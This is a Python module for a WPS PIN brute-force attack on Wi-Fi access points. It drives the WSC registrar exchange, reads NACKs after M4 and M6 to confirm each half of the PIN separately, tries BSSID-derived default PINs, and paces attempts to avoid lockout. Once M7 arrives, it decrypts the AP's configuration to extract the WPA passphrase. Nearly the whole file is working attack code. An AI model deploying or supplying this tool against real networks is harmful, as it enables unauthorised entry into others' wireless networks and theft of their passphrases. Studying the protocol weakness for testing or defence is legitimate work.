"""WPS external-registrar PIN attack state machine.

We play the Registrar; the AP is the Enrollee. Per PIN guess we run the WSC
exchange over an injected :class:`Transport`:

    ->(EAPOL-Start)  <-M1(PKE,N1,MAC)  ->M2(PKR,N2,Auth)  <-M3(E-Hash1/2)
    ->M4(R-Hash1, R-Hash2, ENC[R-S1], Auth)  <-M5 | NACK
    ->M6(ENC[R-S2], Auth)  <-M7 | NACK

R-Hash1 and R-Hash2 are both committed in M4 (each over its own secret
nonce); the enrollee verifies R-Hash1 after R-S1 is revealed in M4 and
R-Hash2 after R-S2 is revealed in M6. A WSC_NACK after M4 means the first
PIN half is wrong; after M6, the second half. Only a genuine M5 (resp. M7)
counts as progress (resp. success) — any other reply is treated as no
progress, never as a crack. Reaching M7 yields the AP's config, from which
we read the WPA passphrase.

Every registrar message M2/M4/M6 carries a WSC Authenticator (HMAC-AuthKey
over the previous message and this one), as a conformant enrollee requires.

Two run modes:
- ``run(pins=[...])`` — try an explicit list (wordlist / defaults), flat.
- ``run()`` (pins=None) — the two-phase 11000-entry keyspace reduction:
  a fast-path default list, then confirm the first half (10^4) and the
  second half (10^3) independently.

The transport is injected so the whole machine is testable with a scripted
enrollee and no hardware.
"""

from __future__ import annotations

import os
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from typing import Protocol

from . import crypto, messages
from .keyspace import default_pins, first_half_candidates, second_half_candidates, validate_pin


class Transport(Protocol):
    """Carries WSC attribute buffers to/from the AP (EAPOL/802.11 is below)."""

    def send(self, frame: bytes) -> None: ...

    def recv(self, timeout: float) -> bytes | None: ...


@dataclass
class WPSAttackResult:
    pin: str | None = None
    passphrase: str | None = None
    attempts: int = 0
    locked: bool = False
    messages: list[str] = field(default_factory=list)
    duration_s: float = 0.0

    def messages_contain_error(self) -> bool:
        return any("error" in m.lower() for m in self.messages)


# Per-attempt outcomes.
_SUCCESS = "success"
_FIRST_OK = "first_ok"  # first half confirmed (probe or full attempt)
_WRONG_FIRST = "wrong_first"
_WRONG_SECOND = "wrong_second"
_LOCKED = "locked"
_NO_REPLY = "no_reply"

_MAX_NO_REPLY = 3
_RECV_TIMEOUT = 1.0


class RegistrarAttack:
    """Drive the WSC registrar exchange to brute-force a WPS PIN."""

    def __init__(self, bssid: str, src_mac: bytes, transport: Transport) -> None:
        self.bssid = bssid.lower()
        self.src_mac = src_mac
        self.transport = transport
        self._passphrase: str | None = None

    def run(
        self,
        pins: list[str] | None = None,
        duration: float = 60.0,
        on_progress: Callable[[str], None] | None = None,
        delay: float = 1.0,
    ) -> WPSAttackResult:
        """Run the attack. *delay* is the conservative inter-attempt pause
        (seconds) that keeps WPS from locking out; tests pass 0.0."""
        result = WPSAttackResult()
        start = time.monotonic()
        deadline = start + duration
        if pins is not None:
            self._run_flat(pins, result, deadline, on_progress, delay)
        else:
            self._run_keyspace(result, deadline, on_progress, delay)
        result.duration_s = time.monotonic() - start
        return result

    # -- modes --------------------------------------------------------------

    def _run_flat(self, pins, result, deadline, on_progress, delay) -> None:
        no_reply = 0
        for i, pin in enumerate(pins):
            if time.monotonic() >= deadline:
                break
            if not validate_pin(pin):
                result.messages.append(f"skip invalid PIN {pin}")
                continue
            if i and delay:
                time.sleep(delay)
            no_reply = self._one(pin, result, on_progress, no_reply)
            if result.pin or result.locked:
                return

    def _run_keyspace(self, result, deadline, on_progress, delay) -> None:
        no_reply = 0
        # Fast path: known default / derived PINs.
        for pin in default_pins(self.bssid):
            if time.monotonic() >= deadline:
                return
            if delay and result.attempts:
                time.sleep(delay)
            no_reply = self._one(pin, result, on_progress, no_reply)
            if result.pin or result.locked:
                return

        # Phase 1: confirm the first half (10^4 candidates).
        confirmed: str | None = None
        for fh in first_half_candidates():
            if time.monotonic() >= deadline:
                return
            if delay and result.attempts:
                time.sleep(delay)
            result.attempts += 1
            if on_progress:
                on_progress(f"probing first half {fh}")
            outcome = self._attempt(fh + "0000", result, stop_after_first=True)
            if outcome == _FIRST_OK:
                confirmed = fh
                result.messages.append(f"first half confirmed: {fh}")
                break
            if outcome == _LOCKED:
                result.locked = True
                result.messages.append("AP setup locked; pausing")
                return
            no_reply = self._track_no_reply(outcome, no_reply, result)
            if result.locked:
                return
        if confirmed is None:
            result.messages.append("first half not found in keyspace")
            return

        # Phase 2: confirm the second half (10^3 candidates).
        for pin in second_half_candidates(confirmed):
            if time.monotonic() >= deadline:
                return
            if delay:
                time.sleep(delay)
            no_reply = self._one(pin, result, on_progress, no_reply)
            if result.pin or result.locked:
                return

    def _one(self, pin, result, on_progress, no_reply) -> int:
        """Run one full attempt, update result, return updated no_reply count."""
        result.attempts += 1
        if on_progress:
            on_progress(f"trying PIN {pin} ({result.attempts})")
        outcome = self._attempt(pin, result)
        if outcome == _SUCCESS:
            result.pin = pin
            result.passphrase = self._passphrase
            result.messages.append(f"cracked PIN {pin}")
            return 0
        if outcome == _LOCKED:
            result.locked = True
            result.messages.append("AP setup locked; pausing")
            return no_reply
        return self._track_no_reply(outcome, no_reply, result)

    def _track_no_reply(self, outcome, no_reply, result) -> int:
        if outcome == _NO_REPLY:
            no_reply += 1
            if no_reply >= _MAX_NO_REPLY:
                result.locked = True
                result.messages.append("no replies; treating as lockout")
            return no_reply
        return 0

    # -- one PIN attempt ----------------------------------------------------

    def _attempt(self, pin: str, result: WPSAttackResult, stop_after_first: bool = False) -> str:
        t = self.transport
        priv, pkr = crypto.dh_keypair()
        n2 = os.urandom(16)

        t.send(b"")  # EAPOL-Start -> expect M1
        m1 = t.recv(_RECV_TIMEOUT)
        if m1 is None:
            return _NO_REPLY
        if self._is_locked(m1):
            return _LOCKED
        if messages.message_type(m1) != messages.M1:
            return _NO_REPLY  # e.g. a beacon's WPS IE, not an EAP-WSC M1
        a1 = messages.decode_attrs(m1)
        pke = a1.get(messages.ATTR_PUBLIC_KEY)
        n1 = a1.get(messages.ATTR_ENROLLEE_NONCE)
        enrollee_mac = a1.get(messages.ATTR_MAC_ADDR)
        if pke is None or n1 is None or enrollee_mac is None:
            return _NO_REPLY  # malformed/partial M1

        shared = crypto.dh_shared_secret(priv, pke)
        authkey, kwk, _ = crypto.derive_keys(shared, n1, enrollee_mac, n2)
        psk1, psk2 = crypto.psk_halves(authkey, pin)

        # Both secret nonces are chosen now; both R-Hashes are committed in M4.
        r_s1, r_s2 = os.urandom(16), os.urandom(16)
        r_hash1 = crypto.e_or_r_hash(authkey, r_s1, psk1, pke, pkr)
        r_hash2 = crypto.e_or_r_hash(authkey, r_s2, psk2, pke, pkr)

        # M2 -> expect M3
        m2 = self._authed(
            m1,
            authkey,
            [
                (messages.ATTR_MESSAGE_TYPE, bytes([messages.M2])),
                (messages.ATTR_REGISTRAR_NONCE, n2),
                (messages.ATTR_PUBLIC_KEY, pkr),
            ],
        )
        t.send(m2)
        m3 = t.recv(_RECV_TIMEOUT)
        if m3 is None:
            return _NO_REPLY
        if self._is_locked(m3):
            return _LOCKED

        # M4: reveal R-S1, commit both R-Hashes -> expect M5 or NACK
        enc_rs1 = crypto.encrypt_settings(
            kwk, authkey, messages.encode_attrs([(messages.ATTR_R_SNONCE1, r_s1)])
        )
        m4 = self._authed(
            m3,
            authkey,
            [
                (messages.ATTR_MESSAGE_TYPE, bytes([messages.M4])),
                (messages.ATTR_R_HASH1, r_hash1),
                (messages.ATTR_R_HASH2, r_hash2),
                (messages.ATTR_ENCR_SETTINGS, enc_rs1),
            ],
        )
        t.send(m4)
        m5 = t.recv(_RECV_TIMEOUT)
        if m5 is None:
            return _NO_REPLY
        if self._is_locked(m5):
            return _LOCKED
        mt5 = messages.message_type(m5)
        if mt5 == messages.WSC_NACK:
            return _WRONG_FIRST
        if mt5 != messages.M5:
            return _NO_REPLY  # unexpected reply is not success
        if stop_after_first:
            return _FIRST_OK

        # M6: reveal R-S2 -> expect M7 or NACK
        enc_rs2 = crypto.encrypt_settings(
            kwk, authkey, messages.encode_attrs([(messages.ATTR_R_SNONCE2, r_s2)])
        )
        m6 = self._authed(
            m5,
            authkey,
            [
                (messages.ATTR_MESSAGE_TYPE, bytes([messages.M6])),
                (messages.ATTR_ENCR_SETTINGS, enc_rs2),
            ],
        )
        t.send(m6)
        m7 = t.recv(_RECV_TIMEOUT)
        if m7 is None:
            return _NO_REPLY
        if self._is_locked(m7):
            return _LOCKED
        mt7 = messages.message_type(m7)
        if mt7 == messages.WSC_NACK:
            return _WRONG_SECOND
        if mt7 != messages.M7:
            return _NO_REPLY  # unexpected reply is not success

        self._recover_passphrase(m7, kwk, authkey, result)
        return _SUCCESS

    def _recover_passphrase(self, m7: bytes, kwk: bytes, authkey: bytes, result) -> None:
        try:
            a7 = messages.decode_attrs(m7)
        except messages.WPSProtocolError as exc:
            result.messages.append(f"M7 decode error: {exc}")
            return
        enc = a7.get(messages.ATTR_ENCR_SETTINGS)
        if enc is None:
            return
        try:
            config = crypto.decrypt_settings(kwk, authkey, enc)
            key = messages.decode_attrs(config).get(messages.ATTR_NETWORK_KEY)
        except (ValueError, messages.WPSProtocolError) as exc:
            result.messages.append(f"M7 decrypt error: {exc}")
            return
        if key is not None:
            self._passphrase = key.decode("utf-8", "replace")

    @staticmethod
    def _authed(prev: bytes, authkey: bytes, attrs: list[tuple[int, bytes]]) -> bytes:
        base = messages.encode_attrs(attrs)
        auth = crypto.authenticator(authkey, prev, base)
        return base + messages.encode_attrs([(messages.ATTR_AUTHENTICATOR, auth)])

    @staticmethod
    def _is_locked(buf: bytes) -> bool:
        try:
            return messages.ATTR_AP_SETUP_LOCKED in messages.decode_attrs(buf)
        except messages.WPSProtocolError:
            return False
